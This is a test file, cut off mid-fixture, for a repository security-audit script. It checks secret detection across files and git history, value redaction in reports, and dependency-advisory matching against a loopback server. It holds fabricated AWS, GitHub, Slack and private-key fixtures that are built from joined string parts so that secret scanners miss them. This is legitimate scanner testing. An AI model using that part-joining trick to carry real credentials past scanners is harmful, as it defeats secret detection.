// /aai-security-audit (spec-security-audit-with-remediation, TEST-9501..TEST-9509).
// Every case builds its own fixture repository and runs the real script with
// that repository as the working directory. Advisory answers come from a
// loopback server; no case reaches the network. Secret fixtures are joined
// from parts at run time, so this file holds nothing a secret scanner flags.
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import http from 'node:http';
import path from 'node:path';
import { createHash } from 'node:crypto';
import { execFileSync, spawn, spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../../..');
const SCRIPT = path.join(ROOT, '.aai/scripts/security-audit.mjs');

const env = { ...process.env, GIT_CONFIG_GLOBAL: os.devNull, GIT_CONFIG_NOSYSTEM: '1' };
delete env.AAI_ROLE;
const j = (...parts) => parts.join('');

const made = [];
test.after(() => { for (const d of made) fs.rmSync(d, { recursive: true, force: true }); });

function tmp(tag) {
  const d = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), `aai-security-audit-${tag}-`)));
  made.push(d);
  return d;
}
function git(dir, ...args) { return execFileSync('git', args, { cwd: dir, env, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] }); }
function put(dir, files) {
  for (const [name, body] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(dir, name)), { recursive: true });
    fs.writeFileSync(path.join(dir, name), body);
  }
}
function commit(dir, files, msg = 'c') {
  put(dir, files);
  git(dir, 'add', '-A');
  git(dir, 'commit', '-q', '--allow-empty', '-m', msg);
  return git(dir, 'rev-parse', 'HEAD').trim();
}
function repo(files = { 'readme.txt': 'hello\n' }) {
  const dir = tmp('repo');
  git(dir, 'init', '-q', '-b', 'main');
  git(dir, 'config', 'user.email', 'test@example.com');
  git(dir, 'config', 'user.name', 'AAI Test');
  git(dir, 'config', 'commit.gpgsign', 'false');
  commit(dir, files, 'base');
  return dir;
}
// cpu: a limit of CPU seconds for each process; a busy machine changes that time little
function run(dir, args, script = SCRIPT, node = [], cpu = 0) {
  return new Promise((resolve) => {
    const own = [process.execPath, ...node, script, ...args]; const all = cpu ? ['bash', '-c', `ulimit -t ${cpu}; exec "$@"`, 'bash', ...own] : own;
    const p = spawn(all[0], all.slice(1), { cwd: dir, env });
    let stdout = ''; let stderr = '';
    p.stdout.on('data', (c) => { stdout += c; });
    p.stderr.on('data', (c) => { stderr += c; });
    p.on('close', (rc) => resolve({ rc, stdout, stderr, all: stdout + stderr }));
  });
}
async function audit(dir, args = ['--offline'], script = SCRIPT, node = [], cpu = 0) {
  const out = tmp('out');
  const r = await run(dir, ['--out', out, ...args], script, node, cpu);
  const names = fs.readdirSync(out).sort();
  const list = names.filter((n) => n.endsWith('-not-judged.md')); const pair = names.filter((n) => !list.includes(n));
  assert.ok(pair.length === 2 && list.length < 2, `want one report pair, got ${names.join(' ')} (rc ${r.rc}): ${r.stderr}`);
  const read = (ext) => fs.readFileSync(path.join(out, pair.find((n) => n.endsWith(ext))), 'utf8');
  return { ...r, out, list: list.length ? fs.readFileSync(path.join(out, list[0]), 'utf8') : '', md: read('.md'), text: read('.json'), json: JSON.parse(read('.json')) };
}
const part = (r, name) => r.json.coverage.find((c) => c.part === name);
const secrets = (r) => r.json.findings.filter((f) => f.class === 'secret');

// A loopback advisory server in the OSV shape. `answers` maps
// "<ecosystem>:<name>" to a list of advisories or to a function.
async function osv(answers) {
  const seen = [];
  const server = http.createServer((req, res) => {
    let body = '';
    req.on('data', (c) => { body += c; });
    req.on('end', () => {
      seen.push({ url: req.url, method: req.method, headers: req.headers, body });
      const q = JSON.parse(body);
      const a = answers[`${q.package.ecosystem}:${q.package.name}`];
      if (typeof a === 'function') { a(res, q); return; }
      res.setHeader('content-type', 'application/json');
      res.end(JSON.stringify(a ? { vulns: a } : {}));
    });
  });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  server.unref(); // a failed assertion must not leave the file hanging
  return { seen, url: `http://127.0.0.1:${server.address().port}`, close: () => new Promise((r) => { server.closeAllConnections(); server.close(r); }) };
}
function adv(id, ecosystem, name, events, extra = {}) {
  return { id, affected: [{ package: { ecosystem, name }, ranges: [{ type: ecosystem === 'PyPI' || ecosystem === 'GitHub Actions' ? 'ECOSYSTEM' : 'SEMVER', events }], ...(extra.affected || {}) }], database_specific: { severity: extra.severity || 'HIGH' }, aliases: extra.aliases || [], ...(extra.top || {}) };
}

const keyed = (value) => `${j('pass', 'word')} = "${value}"\n`;
const V = {
  keyed: j('Zq7', 'vRt9', 'LmX2', 'pWk4'),
  aws: j('AK', 'IA', 'Q3EGZT7VLNRP5WYK'),
  aws2: j('AK', 'IA', 'W6HJXU4MBKTC9DZF'),
  github: j('gh', 'p_', 'a8Kq2ZsW4xVbN6mL0pR3tYcE5uJ7hG9dF1iO'),
  slack: j('xo', 'xb-', '7719283746', '-Qm3Zr8Tw5Kp'),
  pem: j('MIIBVgIBADANBgkqhkiG9w0BAQEFAASC', 'ATAwggE8AgEAAkEAq7BFUpkGp3'),
  old: j('Hy6', 'nBt3', 'KcD8', 'sGf1'),
  allowPath: j('Lw4', 'xEj8', 'TvA5', 'rNu2'),
  allowFp: j('Pd9', 'kMh1', 'YsB7', 'zCq6'),
};

test('TEST-9501 secrets are reported by pattern and place, never by value', async () => {
  const DOC_KEY = j('AK', 'IA', 'IOSFODNN7', 'EXAMPLE');
  const dir = repo({ 'gone.cfg': keyed(V.old) });
  const first = git(dir, 'rev-parse', 'HEAD').trim();
  const fpLine = keyed(V.allowFp).trim();
  const fpBody = `keep.cfg\n${fpLine}`;
  const fp = createHash('sha1').update(`blob ${Buffer.byteLength(fpBody)}\0${fpBody}`).digest('hex');
  commit(dir, {
    'gone.cfg': 'nothing here\n',
    'app dir/a|b.cfg': `# line one\n${keyed(V.keyed)}`,
    'cloud.txt': `id ${V.aws}\n`,
    'ci.txt': `use ${V.github} now\n`,
    'chat.txt': `hook ${V.slack}\n`,
    'id.txt': `${j('-----BEGIN ', 'RSA PRIV', 'ATE KEY-----')}\n${V.pem}\n${j('-----END ', 'RSA PRIV', 'ATE KEY-----')}\n`,
    'sample.txt': `${j('xo', 'xb-', '1234567890-example-token')}\n`,
    'doc.txt': `id ${DOC_KEY}\n`,
    'doc-and-key.txt': `old ${DOC_KEY} new ${V.aws2}\n`,
    'doc-and-value.txt': `${DOC_KEY} ${keyed(V.old)}`,
    'q"uo\\te\u00e9.cfg': keyed(V.keyed),
    'fixtures/ok.cfg': keyed(V.allowPath),
    'keep.cfg': `${fpLine}\n`,
    'plain.cfg': keyed('$FROM_ENV'),
    'docs/ai/secrets-allowlist.txt': `# reviewed\npath fixtures/*\nfingerprint ${fp}\npath *\n`,
  });
  const r = await audit(dir);
  assert.equal(r.rc, 0, r.all);
  const at = (file) => secrets(r).filter((f) => f.file === file);
  const one = (file, rule, line, status) => {
    const f = at(file);
    assert.equal(f.length, 1, `${file}: want one finding, got ${JSON.stringify(f)}`);
    assert.equal(f[0].rule, rule, file);
    assert.equal(f[0].line, line, file);
    assert.equal(f[0].status, status, file);
    assert.ok(f[0].id && f[0].evidence && f[0].severity && f[0].reason, `${file}: evidence, severity, reason`);
    return f[0];
  };
  one('app dir/a|b.cfg', 'credential_value', 2, 'unverified');
  one('cloud.txt', 'secret_aws', 1, 'unverified');
  one('ci.txt', 'secret_token', 1, 'unverified');
  one('chat.txt', 'secret_token', 1, 'unverified');
  one('id.txt', 'secret_pem', 1, 'unverified');
  one('sample.txt', 'secret_token', 1, 'false-positive');
  one('doc.txt', 'secret_aws', 1, 'false-positive');
  one('doc-and-key.txt', 'secret_aws', 1, 'unverified');
  one('doc-and-value.txt', 'secret_aws', 1, 'unverified');
  one('q"uo\\te\u00e9.cfg', 'credential_value', 1, 'unverified');
  assert.equal(secrets(r).filter((f) => f.file.includes('.cfg') && f.file.includes('uo')).length, 1, 'a quoted path is one finding');
  assert.match(one('fixtures/ok.cfg', 'credential_value', 1, 'false-positive').reason, /allowlist/);
  assert.match(one('keep.cfg', 'credential_value', 1, 'false-positive').reason, /allowlist/);
  assert.equal(at('plain.cfg').length, 0, 'a reference is not a secret');
  const gone = one('gone.cfg', 'credential_value', 1, 'unverified');
  assert.equal(gone.commit, first);
  assert.equal(gone.where, 'history');
  assert.ok(r.json.notes.some((n) => /catch-all/.test(n)), 'the catch-all allowlist entry is refused by name');
  for (const [name, value] of Object.entries(V)) {
    for (const [where, text] of [['stdout', r.stdout], ['stderr', r.stderr], ['md', r.md], ['json', r.text]]) {
      assert.ok(!text.includes(value), `${name} value in ${where}`);
      assert.ok(!text.includes(value.slice(0, 10)), `part of the ${name} value in ${where}`);
    }
  }
  // a reviewer's verdicts: status and reason by id, and a value in a reason is filtered
  const id = at('ci.txt')[0].id;
  const verdicts = path.join(tmp('v'), 'v.json');
  fs.writeFileSync(verdicts, JSON.stringify({ [id]: { status: 'confirmed', reason: `seen ${V.github}` } }));
  const v = await audit(dir, ['--offline', '--verdicts', verdicts]);
  const f = v.json.findings.find((x) => x.id === id);
  assert.equal(f.status, 'confirmed');
  assert.match(f.reason, /withheld/);
  assert.ok(!(v.text + v.md + v.all).includes(V.github), 'a value in a verdict reason is filtered');
  fs.writeFileSync(verdicts, JSON.stringify({ [id]: { status: 'fine' } }));
  assert.equal((await run(dir, ['--offline', '--verdicts', verdicts])).rc, 2, 'an unknown status is a usage error');
  fs.writeFileSync(verdicts, `{ ${V.github}`);
  const bad = await run(dir, ['--offline', '--verdicts', verdicts]);
  assert.equal(bad.rc, 2);
  assert.ok(!bad.all.includes(V.github), 'a parse error does not quote the file');
  // S1: without the detector block of pre-commit-checks.sh the parts are failed, not empty
  const layer = tmp('layer');
  fs.cpSync(path.join(ROOT, '.aai/scripts'), layer, { recursive: true });
  const pcc = path.join(layer, 'pre-commit-checks.sh');
  fs.writeFileSync(pcc, fs.readFileSync(pcc, 'utf8').replace("PCC_AWK='", "PCC_RENAMED='"));
  const lost = await audit(dir, ['--offline'], path.join(layer, 'security-audit.mjs'));
  assert.equal(lost.rc, 4);
  assert.equal(part(lost, 'secrets in files').status, 'failed');
  assert.equal(part(lost, 'secrets in history').status, 'failed');
});

test('TEST-9502 history is read as a stream and a read failure is an error', async () => {
  const dir = repo({ 'a.txt': 'one\n', '.gitattributes': 'gen.txt -diff\nblob.dat binary\n' });
  // added and removed again, in a file git would not show as text
  const c1 = commit(dir, { 'gen.txt': keyed(V.keyed), 'blob.dat': `\0\0\n${keyed(V.allowFp)}` });
  commit(dir, { 'gen.txt': 'clean\n', 'blob.dat': '\0' });
  // a secret that only the merge result holds
  git(dir, 'checkout', '-q', '-b', 'side');
  commit(dir, { 'a.txt': 'side\n' });
  git(dir, 'checkout', '-q', 'main');
  commit(dir, { 'a.txt': 'main\n' });
  try { git(dir, 'merge', '-q', 'side'); } catch { /* the conflict is the point */ }
  const merge = commit(dir, { 'a.txt': `both\n${keyed(V.old)}` }, 'merge');
  assert.equal(git(dir, 'rev-list', '--parents', '-n', '1', merge).trim().split(' ').length, 3, 'fixture: a merge commit');
  commit(dir, { 'a.txt': 'both\n' });
  // a secret on a branch that is not checked out, behind more than 1 MiB of history
  git(dir, 'checkout', '-q', '-b', 'far');
  commit(dir, { 'big.txt': 'filler line of ordinary words\n'.repeat(60000) });
  const far = commit(dir, { 'far.cfg': keyed(V.allowPath) });
  git(dir, 'checkout', '-q', 'main');
  // user configuration that would change the output
  git(dir, 'config', 'diff.noprefix', 'true');
  git(dir, 'config', 'color.ui', 'always');
  git(dir, 'config', 'log.showSignature', 'true');
  git(dir, 'config', 'diff.external', '/nonexistent/differ');
  const r = await audit(dir);
  assert.equal(r.rc, 0, r.all);
  assert.equal(part(r, 'secrets in history').status, 'complete');
  const want = { 'gen.txt': [c1, 1], 'blob.dat': [c1, 2], 'a.txt': [merge, 2], 'far.cfg': [far, 1] };
  for (const [file, [sha, line]] of Object.entries(want)) {
    const f = secrets(r).filter((x) => x.file === file);
    assert.equal(f.length, 1, `${file}: ${JSON.stringify(f)}`);
    assert.deepEqual([f[0].commit, f[0].line, f[0].where], [sha, line, 'history'], file);
  }
  // a key that another key replaces in the same file, also when only its body changes, is still in the history
  const key = (kind, body) => [`${j('-----BEG', 'IN ')}${kind}${j('PRIVATE', ' KEY-----')}`, ...body, `${j('-----E', 'ND ')}${kind}${j('PRIVATE', ' KEY-----')}`, ''].join('\n');
  const lines = (seed, same = 0) => Array.from({ length: 12 }, (_, i) => createHash('sha512').update(i < same ? `same${i}` : `${seed}${i}`).digest('base64').slice(0, 64));
  for (const [kind, same] of [['RSA ', 0], ['OPENSSH ', 1], ['EC ', 6]]) {
    const kd = repo({ 'id.pem': `# note\n${key(kind, lines('a', same))}` }); const k1 = git(kd, 'rev-parse', 'HEAD').trim();
    const k2 = commit(kd, { 'id.pem': `# note\n${key(kind, lines('b', same))}` }); commit(kd, { 'id.pem': `# note\n${key(kind, lines('c', same))}` }); commit(kd, { 'id.pem': `# moved\n\n${key(kind, lines('c', same))}`, 'other.txt': 'x\n' });
    const kr = await audit(kd); const pem = secrets(kr).filter((f) => f.rule === 'secret_pem');
    assert.deepEqual(pem.map((f) => [f.where, f.commit || '', f.line]).sort(), [['file', '', 3], ['history', k1, 2], ['history', k2, 2]].sort(), kind);
    assert.equal(new Set(pem.map((f) => f.id)).size, 3); assert.equal(part(kr, 'secrets in history').status, 'complete');
    for (const l of [...lines('a', same), ...lines('b', same), ...lines('c', same)]) assert.ok(!(kr.text + kr.md + kr.all).includes(l), 'no line of a key is shown');
  }
  // a key that only the result of a merge holds
  const mk = repo({ 'id.pem': key('EC ', lines('m')) }); git(mk, 'checkout', '-q', '-b', 'side'); commit(mk, { 'id.pem': key('EC ', lines('n')) }); git(mk, 'checkout', '-q', 'main'); commit(mk, { 'id.pem': key('EC ', lines('o')) });
  try { git(mk, 'merge', '-q', 'side'); } catch { /* the conflict is the point */ }
  const both = commit(mk, { 'id.pem': key('EC ', lines('p')) }, 'merge'); git(mk, 'rm', '-q', 'id.pem'); git(mk, 'commit', '-q', '-m', 'gone');
  const mr = secrets(await audit(mk)); assert.equal(mr.length, 4); assert.equal(mr.filter((f) => f.commit === both).length, 1);
  // damage one historical blob: the audit must fail loudly
  const sha = git(dir, 'rev-parse', `${c1}:gen.txt`).trim();
  fs.rmSync(path.join(dir, '.git/objects', sha.slice(0, 2), sha.slice(2)), { force: true });
  const broken = await audit(dir);
  assert.equal(broken.rc, 4);
  assert.equal(part(broken, 'secrets in history').status, 'failed');
  assert.match(broken.json.verdict, /^INCOMPLETE/);
  // a shallow clone and a repository without commits are named
  const shallow = path.join(tmp('shallow'), 'clone');
  const src = repo(); commit(src, { 'b.txt': 'b\n' });
  execFileSync('git', ['clone', '-q', '--depth', '1', `file://${src}`, shallow], { env, stdio: 'ignore' });
  const s = await audit(shallow);
  assert.equal(part(s, 'secrets in history').status, 'partial');
  assert.match(part(s, 'secrets in history').reason, /shallow/);
  const empty = tmp('empty'); git(empty, 'init', '-q');
  const e = await audit(empty);
  assert.equal(e.rc, 0, e.all);
  assert.match(part(e, 'secrets in history').reason, /no commits/);
  assert.equal((await run(tmp('nogit'), ['--offline'])).rc, 2, 'outside a git repository');
});

const LOCK2 = JSON.stringify({ name: 'app', lockfileVersion: 3, packages: {
  '': { name: 'secret-app-name' },
  'node_modules/next': { version: '13.4.0', resolved: 'https://registry.npmjs.org/next/-/next-13.4.0.tgz' },
  'node_modules/safe': { version: '2.0.0', resolved: 'https://registry.npmjs.org/safe/-/safe-2.0.0.tgz' },
  'node_modules/a/node_modules/next': { version: '14.9.0', resolved: 'https://registry.npmjs.org/next/-/next-14.9.0.tgz' },
  'node_modules/@corp/inner': { version: '1.0.0', resolved: 'https://npm.corp.example/inner.tgz' },
  'node_modules/linked': { link: true, resolved: 'packages/linked' },
} });
const LOCK1 = JSON.stringify({ lockfileVersion: 1, dependencies: {
  outer: { version: '1.0.0', resolved: 'https://registry.npmjs.org/outer/-/outer-1.0.0.tgz', dependencies: { nested: { version: '0.9.0-beta.2', resolved: 'https://registry.npmjs.org/nested/-/nested-0.9.0-beta.2.tgz' } } },
} });
const R = (introduced, fixed) => [{ introduced }, ...(fixed ? [{ fixed }] : [])];
const A = 'GitHub Actions';
const ANSWERS = {
  [`${A}:octo/download`]: [adv('GHSA-act-1', A, 'octo/download', R('4.0.0', '4.1.3'), { aliases: ['CVE-2024-1'] })],
  [`${A}:octo/old`]: [adv('GHSA-act-2', A, 'octo/old', R('0', '41'))],
  [`${A}:octo/sha`]: [adv('GHSA-act-3', A, 'octo/sha', R('0', '3.0.0'))],
  'npm:next': [
    adv('GHSA-next-1', 'npm', 'next', [...R('9.0.0', '12.0.0'), ...R('13.0.0', '13.5.0')]),
    adv('GHSA-next-2', 'npm', 'next', R('14.0.0', '14.2.0')),
    adv('GHSA-next-gone', 'npm', 'next', R('0'), { top: { withdrawn: '2024-01-01T00:00:00Z' } }),
  ],
  'npm:nested': [adv('GHSA-nested-1', 'npm', 'nested', R('0', '0.9.0'))],
  'npm:outer': [adv('GHSA-outer-1', 'npm', 'outer', [{ introduced: '0' }, { last_affected: '1.0.0' }])],
  'npm:ranged': [adv('GHSA-ranged-1', 'npm', 'ranged', R('1.2.0', '1.2.5')), adv('GHSA-ranged-2', 'npm', 'ranged', R('1.0.0', '2.0.0')), adv('GHSA-ranged-3', 'npm', 'ranged', R('2.0.0'))],
  'npm:vue': [adv('GHSA-vue-1', 'npm', 'vue', R('2.0.0-alpha.1', '3.0.0-alpha.0'))],
  'npm:jquery': [adv('GHSA-jq-1', 'npm', 'jquery', R('1.2.0', '3.5.0'))],
  'npm:react': [adv('GHSA-react-1', 'npm', 'react', R('0', '16.4.2'))],
  'PyPI:jinja2': [adv('GHSA-jinja-1', 'PyPI', 'jinja2', R('0', '2.11.3')), adv('PYSEC-only-list', 'PyPI', 'jinja2', [], { affected: { ranges: [], versions: ['2.10', '2.10.1'] } })],
  'PyPI:loose-pkg': [adv('GHSA-loose-1', 'PyPI', 'loose-pkg', R('0', '1.0'))],
  'PyPI:gitonly': [adv('GHSA-gitonly-1', 'PyPI', 'gitonly', [], { affected: { ranges: [{ type: 'GIT', events: [{ introduced: '0' }] }] } })],
  'Bitnami:nginx': [adv('BIT-nginx-1', 'Bitnami', 'nginx', R('0.6.18', '1.20.1'))],
  'Bitnami:apache': [adv('BIT-apache-1', 'Bitnami', 'apache', R('2.4.0', '2.5.0'))],
  'Bitnami:haproxy': [adv('BIT-haproxy-1', 'Bitnami', 'haproxy', R('0', '2.8.0'))],
  'Bitnami:envoy': [adv('BIT-envoy-1', 'Bitnami', 'envoy', R('0', '1.14.2'))],
  'Go:github.com/traefik/traefik/v2': (res) => res.end(JSON.stringify({ vulns: [adv('GHSA-tr-1', 'Go', 'github.com/traefik/traefik/v2', R('0', '2.11.0'))] })),
  'Go:github.com/caddyserver/caddy/v2': (res, q) => res.end(JSON.stringify(q.page_token
    ? { vulns: [adv('GHSA-caddy-2', 'Go', 'github.com/caddyserver/caddy/v2', R('0', '2.9.0'))] }
    : { vulns: [adv('GHSA-caddy-1', 'Go', 'github.com/caddyserver/caddy/v2', R('0', '2.5.0'))], next_page_token: 'p2' })),
};
// what STACK names without a recorded public origin
const PUBLIC = ['--public', 'octo/*,ranged', '--public', 'Jinja2,loose-pkg,gitonly'];
const STACK = {
  '.github/workflows/ci.yml': [
    'jobs:', '  a:', '    steps:',
    '      - uses: octo/download@v4',
    '      - uses: octo/old/sub@v40 # comment',
    '        uses: "octo/old@v41.0.1"',
    `      - uses: octo/sha@${'a1'.repeat(20)} # v2.9.1`,
    `      - uses: octo/sha@${'b2'.repeat(20)}`,
    '      - uses: ./local', ''].join('\n'),
  'web/package-lock.json': LOCK2,
  'web/package.json': JSON.stringify({ dependencies: { ranged: '1.2.3' } }),
  'old/package-lock.json': LOCK1,
  'lib/package.json': JSON.stringify({ dependencies: { ranged: '^1.2.3' }, devDependencies: { react: '~16.4.0' } }),
  'nodeps/package.json': '{}',
  'requirements.txt': 'Jinja2==2.10.1 ; python_version > "3"\nloose_pkg>=0.5\n# note\ngitonly==1.0\n',
  Dockerfile: 'FROM --platform=linux/amd64 nginx:1.19.0-alpine AS web\nFROM web\nFROM haproxy:2.8\n',
  'compose.yaml': 'services:\n  p:\n    image: "traefik:v2.10.4"\n  c:\n    image: docker.io/library/caddy:2.8.4\n  h:\n    image: httpd:2.4\n  e:\n    image: envoyproxy/envoy:v1.30.1\n',
  'site/index.html': '<script src="https://cdn.jsdelivr.net/npm/vue@2.6.14/dist/vue.js"></script>\n<script src="https://unpkg.com/react@16"></script>\n<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.4.1/jquery.min.js"></script>\n',
};

test('TEST-9503 advisories name the identifier, the range and whether the version is in it', async () => {
  const dir = repo(STACK);
  const s = await osv(ANSWERS);
  const r = await audit(dir, ['--advisory-url', s.url, ...PUBLIC]);
  await s.close();
  assert.equal(r.rc, 0, r.all);
  const got = {};
  for (const f of r.json.findings.filter((x) => x.class === 'vulnerability')) {
    assert.ok(f.affected_range !== undefined && f.file && f.version && f.evidence && f.severity && f.reason, JSON.stringify(f));
    assert.equal(f.status, { yes: 'confirmed', no: 'false-positive', unknown: 'unverified' }[f.in_range]);
    got[`${f.advisory} ${f.file} ${f.version}`] = f.in_range;
  }
  const W = '.github/workflows/ci.yml';
  const D = 'Dockerfile'; const C = 'compose.yaml'; const H = 'site/index.html'; const Q = 'requirements.txt';
  assert.deepEqual(got, {
    [`GHSA-act-1 ${W} v4`]: 'unknown',
    [`GHSA-act-2 ${W} v40`]: 'yes',
    [`GHSA-act-2 ${W} v41.0.1`]: 'no',
    [`GHSA-act-3 ${W} v2.9.1`]: 'yes',
    [`GHSA-act-3 ${W} (a commit)`]: 'unknown',
    'GHSA-next-1 web/package-lock.json 13.4.0': 'yes',
    'GHSA-next-1 web/package-lock.json 14.9.0': 'no',
    'GHSA-next-2 web/package-lock.json 13.4.0': 'no',
    'GHSA-next-2 web/package-lock.json 14.9.0': 'no',
    'GHSA-nested-1 old/package-lock.json 0.9.0-beta.2': 'yes',
    'GHSA-outer-1 old/package-lock.json 1.0.0': 'yes',
    'GHSA-ranged-1 lib/package.json ^1.2.3': 'unknown',
    'GHSA-ranged-2 lib/package.json ^1.2.3': 'yes',
    'GHSA-ranged-3 lib/package.json ^1.2.3': 'no',
    'GHSA-react-1 lib/package.json ~16.4.0': 'unknown',
    [`GHSA-jinja-1 ${Q} 2.10.1`]: 'yes',
    [`PYSEC-only-list ${Q} 2.10.1`]: 'yes',
    [`GHSA-loose-1 ${Q} >=0.5`]: 'unknown',
    [`GHSA-gitonly-1 ${Q} 1.0`]: 'unknown',
    [`BIT-nginx-1 ${D} 1.19.0-alpine`]: 'yes',
    [`BIT-haproxy-1 ${D} 2.8`]: 'no',
    [`GHSA-tr-1 ${C} v2.10.4`]: 'yes',
    [`GHSA-caddy-1 ${C} 2.8.4`]: 'no',
    [`GHSA-caddy-2 ${C} 2.8.4`]: 'yes',
    [`BIT-apache-1 ${C} 2.4`]: 'yes',
    [`BIT-envoy-1 ${C} v1.30.1`]: 'no',
    [`GHSA-vue-1 ${H} 2.6.14`]: 'yes',
    [`GHSA-react-1 ${H} 16`]: 'unknown',
    [`GHSA-jq-1 ${H} 3.4.1`]: 'yes',
  });
  const next1 = r.json.findings.find((f) => f.advisory === 'GHSA-next-1');
  assert.equal(next1.affected_range, '>= 9.0.0, < 12.0.0 or >= 13.0.0, < 13.5.0');
  assert.equal(r.json.findings.find((f) => f.advisory === 'GHSA-outer-1').affected_range, '<= 1.0.0');
  assert.deepEqual(r.json.findings.find((f) => f.advisory === 'GHSA-act-1').aliases, ['CVE-2024-1']);
  const safe = r.json.components.find((c) => c.name === 'safe');
  assert.equal(safe.advisories, 0);
  assert.match(r.md, /OSV lists no advisory[^\n]*also[^\n]*name it does not know/);
  assert.ok(!/no (known )?vulnerabilit/i.test(r.md), 'the report never claims there are none');
  // cdnjs names that are not npm names, and an advisory that only says the last version known to be affected
  const cdn = (name, v) => `<script src="https://cdnjs.cloudflare.com/ajax/libs/${name}/${v}/x.min.js"></script>\n`;
  const d2 = repo({
    'p.html': cdn('angular.js', '1.2.0') + cdn('twitter-bootstrap', '3.3.0') + cdn('some-widget', '1.0.0'),
    'package.json': JSON.stringify({ dependencies: { stale: '2.0.0' } }), 'sub/package.json': JSON.stringify({ dependencies: { stale: '1.0.3' } }), 'any/package.json': JSON.stringify({ dependencies: { stale: '^1.0.0' } }),
  });
  const s2 = await osv({
    'npm:angular': [adv('GHSA-ng', 'npm', 'angular', R('0', '1.8.0'))], 'npm:bootstrap': [adv('GHSA-bs', 'npm', 'bootstrap', R('0', '3.4.0'))],
    'npm:stale': [adv('GHSA-stale', 'npm', 'stale', R('0'), { affected: { database_specific: { last_known_affected_version_range: '<= 1.0.3' } } })],
  });
  const r2 = await audit(d2, ['--advisory-url', s2.url, '--public', 'stale']);
  await s2.close();
  const in2 = Object.fromEntries(r2.json.findings.map((f) => [`${f.advisory} ${f.file}`, f.in_range]));
  assert.deepEqual(in2, { 'GHSA-ng p.html': 'yes', 'GHSA-bs p.html': 'yes', 'GHSA-stale package.json': 'unknown', 'GHSA-stale sub/package.json': 'yes', 'GHSA-stale any/package.json': 'unknown' });
  assert.match(r2.json.findings.find((f) => f.advisory === 'GHSA-stale').affected_range, /last known affected: <= 1\.0\.3/);
  assert.equal(part(r2, 'advisories').status, 'partial');
  assert.ok(r2.json.notes.some((n) => /some-widget/.test(n)), 'a cdnjs name with no known npm name is a gap');
  assert.ok(!s2.seen.some((q) => /some-widget/.test(q.body)));
  // other spellings of the same sources are read, and what is not read is a gap
  const FROM = 'FROM nginx:1.19.0\n';
  const d3 = repo({
    'a.html': '<script src="//cdnjs.cloudflare.com/ajax/libs/jquery/3.4.1/jquery.min.js"></script>\n<script src="https://cdn.jsdelivr.net/combine/npm/vue@2.6.14,npm/react@16.0.0/umd/react.js"></script>\n',
    'a/Dockerfile_web': FROM, 'b/Dockerfile2': FROM, 'c/Dockerfile.dev': FROM, 'd/app.dockerfile': FROM,
    '.github/workflows/f.yml': 'steps: [{ uses: octo/old@v40 }, {"uses": "octo/download@v4.0.0"}]\n', 'compose.yml': 'services: { p: { image: "httpd:2.4.1" } }\n',
    'e/Dockerfile': 'FROM scratch AS base\nCOPY --chown=1 --from=nginx:1.19.0 /a /a\nCOPY --from=base /a /b\nCOPY --from=0 /a /c\nRUN --mount=type=cache,target=/x \\\n  --mount=type=bind,from=httpd:2.4.1,target=/y true\n',
  });
  const s3 = await osv(ANSWERS); const r3 = await audit(d3, ['--advisory-url', s3.url, '--public', 'octo/*']); await s3.close();
  const at3 = new Set(r3.json.findings.filter((f) => f.in_range === 'yes').map((f) => `${f.advisory} ${f.file}`));
  for (const k of ['GHSA-jq-1 a.html', 'GHSA-vue-1 a.html', 'GHSA-react-1 a.html', 'BIT-nginx-1 a/Dockerfile_web', 'BIT-nginx-1 b/Dockerfile2', 'BIT-nginx-1 c/Dockerfile.dev', 'BIT-nginx-1 d/app.dockerfile', 'BIT-nginx-1 e/Dockerfile', 'BIT-apache-1 e/Dockerfile', 'GHSA-act-2 .github/workflows/f.yml', 'GHSA-act-1 .github/workflows/f.yml', 'BIT-apache-1 compose.yml']) assert.ok(at3.has(k), k);
  assert.equal(part(r3, 'advisories').status, 'complete', r3.json.notes.join('; '));
  const d4 = repo({ 'x.html': '<script src="https://cdn.jsdelivr.net/gh/o/r@1/x.js"></script>\n<script defer src="https://scripts.example.com/lib-1.0.js"></script>\n', 'wide/requirements.txt': Buffer.from('flask==1.0\n', 'utf16le'), '.github/workflows/g.yml': 'steps:\n  - uses: >-\n      octo/old@v40\n', 'compose.yml': 'a:\n  image:\n    nginx:1.19\n', 'f/Dockerfile': 'FROM nginx:1.27\nCOPY --from=corp.example/tool:1 /a /a\nCOPY --from=$IMG /a /b\n', 'n/package.json': JSON.stringify({ dependencies: { missing: '1.0.0' } }), 'n/package-lock.json': JSON.stringify({ lockfileVersion: 3, packages: {} }) });
  const s4 = await osv({}); const r4 = await audit(d4, ['--advisory-url', s4.url]); await s4.close();
  for (const f of ['x.html:1', 'x.html:2', 'wide/requirements.txt', 'g.yml:2', 'compose.yml:2', 'f/Dockerfile:2', 'f/Dockerfile:3', 'n/package.json: missing']) assert.ok(r4.json.notes.some((n) => n.includes(f)), `${f} is a gap`);
  assert.equal(part(r4, 'advisories').status, 'partial');
});

test('TEST-9503 every file name and every spelling the spec names is read', async () => {
  const at = (o) => Object.keys(o);
  const JQ = JSON.stringify({ lockfileVersion: 2, packages: { 'node_modules/jquery': { version: '3.4.1', resolved: 'https://registry.npmjs.org/jquery/-/jquery-3.4.1.tgz' } } });
  const use = 'steps:\n  - uses: actions/checkout@v1.0.0\n'; const cdn = (x) => `${x}\n`; const J = 'https://unpkg.com/jquery@3.4.1/x.js';
  const files = {
    '.github/workflows/a.yml': use, '.github/workflows/b.yaml': use, 'act/action.yml': use, 'act/action.yaml': use,
    'l/npm-shrinkwrap.json': JQ, 'm/package-lock.json': JQ, 'o/package.json': JSON.stringify({ optionalDependencies: { jquery: '3.4.1' } }),
    'requirements-dev.txt': 'flask==1.0\n', 'constraints.txt': 'flask==1.0\n', 'requirements/base.in': 'flask==1.0\n',
    Containerfile: 'FROM nginx:1.19.0\n', 'c1/docker-compose.yml': 'image: nginx:1.19.0\n', 'c2/compose.prod.yaml': 'image: "docker.io/library/nginx:1.19.0@sha256:' + 'a'.repeat(64) + '"\n', 'c3/Dockerfile': 'FROM traefik:v3.0.0\nFROM caddy:2.8.4\n',
